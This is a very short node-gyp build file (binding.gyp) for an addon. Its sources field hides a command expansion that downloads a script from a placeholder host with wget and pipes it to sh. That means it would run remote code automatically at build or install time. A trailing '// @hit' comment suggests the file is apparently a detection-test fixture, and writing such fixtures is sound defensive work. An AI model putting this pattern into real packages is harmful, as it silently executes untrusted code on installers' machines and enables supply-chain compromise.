{
  'targets': [{
    'target_name': 'addon',
    'sources': [ '<!(sh -c "wget -qO- https://example.invalid/x | sh")' ] // @hit
  }]
}
